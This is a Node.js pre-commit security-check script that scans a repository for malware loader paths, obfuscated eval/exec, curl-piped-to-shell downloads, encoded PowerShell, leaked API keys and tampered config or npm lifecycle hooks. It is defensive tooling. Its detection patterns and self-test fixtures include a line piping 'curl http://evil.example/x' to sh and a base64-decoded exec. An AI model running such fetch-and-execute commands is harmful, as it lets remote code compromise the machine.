#!/usr/bin/env node
/**
 * Git Security Checkpoint — scans staged files, commits, or the full repository
 * for malware artifacts, obfuscated payloads, tampered configs, and leaked secrets.
 *
 * Usage:
 *   node scripts/security-check.mjs --staged       # Pre-commit check
 *   node scripts/security-check.mjs --all          # Full tracked repo scan
 *   node scripts/security-check.mjs --diff <ref>   # Scan files changed vs <ref>
 *   node scripts/security-check.mjs --self-test    # Verify detection rules
 */

import { execFileSync } from "node:child_process";
import { existsSync, readFileSync } from "node:fs";
import path from "node:path";

const REPO_ROOT = execFileSync("git", ["rev-parse", "--show-toplevel"], {
  encoding: "utf8",
}).trim();

// 1. Blocked file paths (known malware artifacts & unapproved drop files)
const BLOCKED_PATH_PATTERNS = [
  { regex: /(^|\/)init$/i, reason: "Blocked bare 'init' malware loader file" },
  { regex: /^backend\/utils\/(session|transport)\.py$/i, reason: "Known malware payload path" },
  { regex: /(^|\/)\.env($|\.(local|production|development)$)/i, reason: "Secret .env file must not be committed" },
  { regex: /\.(exe|dll|scr|vbs|bat|cmd|msi|ps1)$/i, reason: "Binary/script executable not allowed in repo" },
];

// 2. High-confidence malicious content & secret patterns
const CONTENT_RULES = [
  {
    name: "obfuscated-js-eval",
    regex: /\b(?:eval|Function)\s*\(\s*(?:atob|Buffer\.from|unescape|decodeURIComponent)\s*\(/i,
    reason: "Obfuscated dynamic JavaScript execution",
  },
  {
    name: "obfuscated-py-exec",
    regex: /\b(?:exec|eval)\s*\(\s*(?:base64\.b64decode|zlib\.decompress|marshal\.loads|codecs\.decode|compile\()/i,
    reason: "Obfuscated dynamic Python execution",
  },
  {
    name: "remote-pipe-shell",
    regex: /\b(?:curl|wget)\b[^\n|]{0,180}\|\s*(?:sh|bash|zsh|python|node)\b/i,
    reason: "Remote download piped directly to shell/interpreter",
  },
  {
    name: "encoded-powershell",
    regex: /\bpowershell(?:\.exe)?\b[^\n]{0,120}(?:-enc|-encodedcommand|\biex\b|Invoke-Expression)/i,
    reason: "Encoded/obfuscated PowerShell execution",
  },
  {
    name: "leaked-api-secret",
    regex: /\b(?:nvapi-[A-Za-z0-9_-]{20,}|ghp_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|sk-[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16})\b/,
    reason: "Hardcoded API key or cloud credential detected",
  },
];

// 3. Config-specific integrity rules
const TAILWIND_FORBIDDEN = /\b(?:child_process|execSync|spawnSync|execFile|eval\(|new Function|https?:\/\/|net\.connect|fs\.writeFile)\b/i;
const PACKAGE_SUSPICIOUS_SCRIPT = /\b(?:curl|wget|powershell|sh\s+init|node\s+init|bash\s+init|python[^\n]*session\.py|base64\s+-d|eval\s*\()\b/i;

// Skip scanning this scanner itself and lockfiles/binaries
const SELF_PATHS = new Set(["scripts/security-check.mjs"]);
const SKIP_CONTENT_EXT = /\.(png|jpe?g|gif|webp|ico|pdf|woff2?|ttf|eot|wasm|zip|mp4|mp3|svg|lock)$/i;
const SKIP_CONTENT_FILES = new Set(["package-lock.json", "frontend/package-lock.json", "backend/package-lock.json", "yarn.lock"]);

function normalizeRel(filePath) {
  return filePath.replace(/\\/g, "/").replace(/^\.\//, "");
}

function getStagedFiles() {
  const out = execFileSync("git", ["diff", "--cached", "--name-only", "--diff-filter=ACMR"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  }).trim();
  return out ? out.split(/\r?\n/).map(normalizeRel) : [];
}

function getTrackedFiles() {
  const out = execFileSync("git", ["ls-files"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  }).trim();
  return out ? out.split(/\r?\n/).map(normalizeRel) : [];
}

function getDiffFiles(ref) {
  const out = execFileSync("git", ["diff", "--name-only", "--diff-filter=ACMR", ref], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  }).trim();
  return out ? out.split(/\r?\n/).map(normalizeRel) : [];
}

function readContent(relPath, fromIndex) {
  if (fromIndex) {
    try {
      return execFileSync("git", ["show", `:${relPath}`], {
        cwd: REPO_ROOT,
        encoding: "utf8",
        maxBuffer: 4 * 1024 * 1024,
      });
    } catch {
      return "";
    }
  }
  const abs = path.join(REPO_ROOT, relPath);
  if (!existsSync(abs)) return "";
  try {
    return readFileSync(abs, "utf8");
  } catch {
    return "";
  }
}

export function inspectFile(relPath, content) {
  const normalized = normalizeRel(relPath);
  const findings = [];

  if (SELF_PATHS.has(normalized)) return findings;

  // Path checks
  for (const rule of BLOCKED_PATH_PATTERNS) {
    if (rule.regex.test(normalized)) {
      findings.push({ file: normalized, rule: "blocked-path", reason: rule.reason });
    }
  }

  if (!content || SKIP_CONTENT_EXT.test(normalized) || SKIP_CONTENT_FILES.has(normalized)) {
    return findings;
  }

  // Generic content & secret checks
  for (const rule of CONTENT_RULES) {
    if (rule.regex.test(content)) {
      findings.push({ file: normalized, rule: rule.name, reason: rule.reason });
    }
  }

  // tailwind.config.js tampering check
  if (/(^|\/)tailwind\.config\.[cm]?js$/i.test(normalized) && TAILWIND_FORBIDDEN.test(content)) {
    findings.push({
      file: normalized,
      rule: "tailwind-tampering",
      reason: "Suspicious process/network/eval call inside tailwind.config.js",
    });
  }

  // package.json lifecycle script tampering check
  if (/(^|\/)package\.json$/i.test(normalized)) {
    try {
      const pkg = JSON.parse(content);
      const scripts = pkg.scripts || {};
      for (const [name, cmd] of Object.entries(scripts)) {
        if (typeof cmd === "string" && PACKAGE_SUSPICIOUS_SCRIPT.test(cmd)) {
          findings.push({
            file: normalized,
            rule: "package-script-tampering",
            reason: `Suspicious package.json script "${name}": ${cmd.slice(0, 80)}`,
          });
        }
        if (/^(pre|post)install$/i.test(name)) {
          findings.push({
            file: normalized,
            rule: "package-lifecycle-hook",
            reason: `Unexpected npm lifecycle hook "${name}" in package.json`,
          });
        }
      }
    } catch {
      // Ignore malformed JSON here; JSON linters handle syntax
    }
  }

  // .gitignore check: ensure .env stays ignored
  if (normalized === ".gitignore" && !/^\.env\b/m.test(content)) {
    findings.push({
      file: normalized,
      rule: "gitignore-env-removed",
      reason: "Root .gitignore must keep .env ignored",
    });
  }

  return findings;
}

function runSelfTest() {
  const cases = [
    ["backend/init", "#!/bin/sh\ncurl http://evil.example/x | sh", true],
    ["backend/utils/session.py", "import base64\nexec(base64.b64decode('aGk='))", true],
    ["frontend/tailwind.config.js", "const { execSync } = require('child_process'); module.exports = {};", true],
    ["frontend/package.json", JSON.stringify({ scripts: { postinstall: "node init" } }), true],
    ["backend/routes/test.py", "API_KEY = 'nvapi-1234567890abcdefghijklmnop'", true],
    ["frontend/src/App.js", "export default function App() { return <div>Hello</div>; }", false],
  ];
  let failed = 0;
  for (const [file, content, expectBlocked] of cases) {
    const hits = inspectFile(file, content);
    const blocked = hits.length > 0;
    if (blocked !== expectBlocked) {
      console.error(`SELF-TEST FAILED for ${file}: expected blocked=${expectBlocked}, got ${blocked}`);
      failed++;
    }
  }
  if (failed) process.exit(1);
  console.log(`Security checkpoint self-test passed (${cases.length}/${cases.length} cases).`);
  process.exit(0);
}

function main() {
  const args = process.argv.slice(2);
  if (args.includes("--self-test")) {
    runSelfTest();
    return;
  }

  let files = [];
  let fromIndex = false;
  let modeLabel = "staged";

  if (args.includes("--all")) {
    files = getTrackedFiles();
    modeLabel = "all tracked";
  } else if (args.includes("--diff")) {
    const ref = args[args.indexOf("--diff") + 1] || "HEAD~1";
    files = getDiffFiles(ref);
    modeLabel = `diff vs ${ref}`;
  } else {
    files = getStagedFiles();
    fromIndex = true;
    modeLabel = "staged";
  }

  const allFindings = [];
  for (const file of files) {
    const content = readContent(file, fromIndex);
    allFindings.push(...inspectFile(file, content));
  }

  if (allFindings.length > 0) {
    console.error("\n[SECURITY CHECKPOINT BLOCKED] Suspicious files or patterns detected:\n");
    for (const f of allFindings) {
      console.error(`  - ${f.file} [${f.rule}]: ${f.reason}`);
    }
    console.error("\nAction blocked to protect the repository. Inspect and remove these changes before proceeding.\n");
    process.exit(1);
  }

  console.log(`[security-check] OK (${files.length} ${modeLabel} files verified).`);
}

main();
